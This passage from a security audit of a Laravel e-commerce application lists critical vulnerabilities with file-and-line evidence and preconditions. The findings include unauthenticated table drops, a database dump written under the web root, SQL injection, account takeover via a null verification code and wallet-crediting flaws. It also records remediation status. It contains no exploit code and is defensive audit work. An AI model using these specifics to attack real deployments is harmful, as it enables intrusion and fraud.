| SEC-48 | `customers/{id}` uses `auth()->user()` on a public route, which returns HTTP 500 rather than leaking data | `api.php:278` | Add auth. |
| SEC-49 | Outdated or vulnerable dependencies (Laravel 10 is out of security support; jQuery, moment and lodash have known CVEs) | See `07-dependency-audit.md` | See the roadmap. |

---

## H. Positive controls observed

- Passwords are hashed with bcrypt (`config/hashing.php`) using `Hash::make`.
- Web routes have CSRF protection, apart from the exemptions listed.
- Registration does not accept `user_type`. The API profile update modifies only name, phone and password.
- These API endpoints are correctly scoped to the authenticated user: purchase history, order cancel, wishlist, followed sellers, address create, list and delete, wallet history, notifications, seller order list and detail, seller refund approve and reject, seller product edit, duplicate and destroy, and delivery-boy order details.
- The web cart computes prices on the server (`CartUtility::get_price`).
- The web uploader includes an SVG sanitiser package (`enshrined/svg-sanitize`). Its use on every path needs verification.

## I. Critical-finding validation record (2026-11-21, second pass)

I re-checked each Critical finding against the code, independently of the first pass. For each one I checked: (a) the route's middleware and group nesting in its route file, (b) constructor middleware on the controller **and** its base class, (c) any validation or sanitisation upstream of the vulnerable line, and (d) the data preconditions. No code was executed.

**Global facts checked:**
- `App\Http\Controllers\Controller` and `Api\V2\Controller` declare no middleware.
- None of these controllers has constructor middleware: AdminController, StripeController, VoguepayController, UpdateController, AizUploadController, SearchController, SslcommerzController, and the API Profile, File, PasswordReset, Auth, Wallet, Order, DeliveryBoy and Seller/Order controllers.
- `LanguageController`'s permission middleware applies only to `index`, `create`, `edit` and `destroy`. `HomeController`'s `auth` middleware is commented out (`:264`).

| ID | Result | Route protection checked | Key evidence | Preconditions / notes |
|---|---|---|---|---|
| SEC-01 | **Valid** | `admin.php:990` is after the admin group closes (group opens `:103`); no outer group | `AdminController.php:242-251, 293-310, 355-376`; `Helpers.php:678-684, 754-759` | `seller_homepage_urls()` returns false only for the exact reply `"bad"`. A cURL failure returns `false`, and `false == "bad"` is false in PHP 8, so the check **fails open**. |
| SEC-02 | **Valid** | `web.php:381`, `:492` top-level; `Handler.php:51-52` | `LanguageController.php:307-336`; `StripeController.php:84-111`; `NgeniusUtility.php:196-203` | Triggered only when the vendor server replies `"bad"` and `DEMO_MODE != On`. |
| SEC-03 | **Valid** | `web.php:437-442` group has no middleware | `VoguepayController.php:72-111` | Same remote trigger. The dump uses the relative path `sqlbackups/`, which resolves under the web root. |
| SEC-04 | **Valid** | `web.php:122-135` HomeController group has no middleware; CSRF-exempt `VerifyCsrfToken.php:39` | `HomeController.php:1043-1059`; `config/filesystems.php:46-49` (local disk root = `public_path()`) | None. |
| SEC-05 | **Valid (refined)** | `admin.php:94-100` precede the admin group | `UpdateController.php:26-67` | Needs a zip `Upload` id; uploading needs a session. Wording updated above. |
| SEC-06 | **Valid** | `web.php:85-91` group has no middleware | `AizUploadController.php:391-396` | `get_preview_files` never calls `auth()`. |
| SEC-07 | **Valid** | `web.php:216-220` Search group has no middleware | `SearchController.php:25, 125-131, 621, 653-658` | No escaping between reading `$request->keyword`/`search` and `orderByRaw`. |
| SEC-08 | **Valid** | `api.php:202-206` `auth:sanctum` only | `Api/V2/ProfileController.php:104-133`; `FileController.php:36-50` | Any account type. |
| SEC-09 | **Valid** | `web.php:127` inside the unprotected HomeController group | `HomeController.php:928-943`; `Kernel.php:30` | `users.verification_code` is `TEXT DEFAULT NULL`, and the installer never sets it for the admin, so the admin matches `IS NULL`. The attacker needs the admin's email. |
| SEC-10 | **Valid** | `api.php:29-33` no auth | `PasswordResetController.php:63-81` | No identifier is needed at all. |
| SEC-11 | **Valid** | `api.php:17` public | `Api/V2/AuthController.php:241-300` (`:288` uses `$request->provider`) | Needs a valid provider token for *any* account plus the victim's provider id. |
| SEC-12 | **Valid** | `RouteServiceProvider.txt:362-365` (`api` group) plus `api_seller.php:9` `auth:sanctum` only | `OrderService.php:16-27, 92-121` | Any token, including customers. |
| SEC-13 | **Valid (worse than first stated)** | `api.php:190` `auth:sanctum` only | `Api/V2/WalletController.php:28-56`; `Api/V2/OrderController.php:22-116` (`set_paid`) | A negative amount also credits the wallet. |
| SEC-14 | **Valid (conditional)** | `api.php:52-66` `auth:sanctum` only | `DeliveryBoyController.php:289-345` | The paid/earnings effect needs the Delivery Boy addon. Status tampering works today. |
| SEC-15 | **Valid** | `web.php:256-262` no middleware; CSRF-exempt `/sslcommerz*` | `SslcommerzController.php:104-143`; `CheckoutController.php:355-373`; `WalletController.php:39-50` | `checkout_done` trusts the passed id. `wallet_payment_done` credits `Auth::user()`, which was set from `value_d`. |

**Outcome:** 15 of 15 Critical findings are valid. SEC-05 and SEC-14 have refined preconditions. SEC-13 has an additional negative-amount vector. No finding was a false positive. Severity counts are unchanged.

## K. Findings added during remediation (2026-11-22)

| ID | Severity | Title | Evidence (original code) | Status |
|---|---|---|---|---|
| SEC-50 | Critical | `GET /compare/details/{addon}` dropped that addon's tables for any visitor. The remote reply was hard-coded to `"bad"`. | `CompareController::details`; `Helpers.php` `translation_tables()`; `routes/web.php:281` | Fixed (`a58140d`) |
| SEC-51 | Critical | `GET /email-change/callback` with an empty code logged the visitor in as the first account with no pending email change (normally the admin) and overwrote its email | `HomeController::email_change_callback` | Fixed (`0ac4984`) |

With these, the totals are **17 Critical** and 51 findings overall.

**Remediation status:** see `09-remediation-log.md`. All P0 and P1 code items are fixed and tested, **except P0-08 for gateways other than SSLCommerz**, which remains open. Deployment actions are listed there.

## J. Not audited (requires follow-up)

- 18 web payment gateway callbacks besides SSLCommerz and Stripe. Each must be checked for server-side verification, amount and currency matching, idempotency and ownership. **Given SEC-15, assume they are vulnerable until each one is verified.**
- Coupon and discount logic on the web, refunds (web), club points, affiliate, offline payment approval.
- Stored XSS in Blade (`{!! !!}` with seller- or customer-authored content), CSV and Excel import injection, and digital-product download authorisation.
- Addon controllers absent from this copy (delivery boy web, refund web, POS web, OTP, affiliate, club points, seller packages web, and several payment addons).
